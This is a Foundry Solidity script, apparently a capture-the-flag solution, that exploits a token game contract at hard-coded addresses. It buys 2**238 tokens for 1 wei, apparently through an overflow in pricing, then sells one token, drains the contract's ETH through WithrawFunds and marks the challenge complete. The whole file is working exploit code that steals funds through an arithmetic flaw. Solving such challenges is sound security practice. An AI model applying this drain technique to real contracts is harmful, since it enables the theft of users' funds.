pragma solidity 0.8.13;

import {Script, console} from "forge-std/Script.sol";

interface IVaultToken {
    function balanceOf(address) external view returns (uint256);
}

interface IToken {
    function buy(uint256 numTokens) external payable;
    function sell(uint256 numTokens) external;
    function WithrawFunds() external;
    function isComplete() external view returns (bool);
    function drained() external view returns (bool);
}

interface ITokenFactoryGame {
    function register(string calldata) external returns (address);
    function Complete(address token) external;
    function winners(uint256)
        external
        view
        returns (address winner, address token, string memory playerName);
}

contract ExploitVaultScript is Script {
    IVaultToken public vaultToken;
    IToken public token;
    ITokenFactoryGame public factory;


    function run() external {
        uint256 privateKey = vm.envUint("ATTACK_PRIVATE_KEY");
        address player = vm.addr(privateKey);

        vm.startBroadcast(privateKey);

        factory = ITokenFactoryGame(0x57194636816DdB2B0B0c257E679Db8553CeEDfa2);
        vaultToken = IVaultToken(0x1F75cdb5c9F0513Cea9F3E8aaB9F3B49cedB405b);

        address tokenAddress = factory.register("H4ck3d");
        token = IToken(tokenAddress);
        
        console.log("Token Address: ", tokenAddress);
        console.log("Player ETH Before: ", player.balance);
        console.log("Contract ETH Before: ", address(tokenAddress).balance);
        console.log("Contract Vault Token Before: ", vaultToken.balanceOf(tokenAddress));

        //Step 1: Buy tokens
        console.log("\n ==== Step One Buying Tokens ====");
        uint256 numToken = 2 ** 238;
        token.buy{value: 1 wei}(numToken);

        //Step 2: Sell tokens
        console.log("\n ==== Step Two Selling Tokens ====");
        token.sell(1);

        console.log("Contract Vault Token After: ", vaultToken.balanceOf(tokenAddress));

        //Step 3: Drain ETH
        token.WithrawFunds();
        console.log("Player ETH After: ", player.balance);
        console.log("Contract ETH After: ", address(tokenAddress).balance);
        console.log("Is Complete: ", token.isComplete());
        console.log("Is Drained: ", token.drained());


        //Step 4: Complete the challenge
        console.log("\n ==== Step Four Completing Challenge ====");
        factory.Complete(tokenAddress);

        vm.stopBroadcast();

    }

}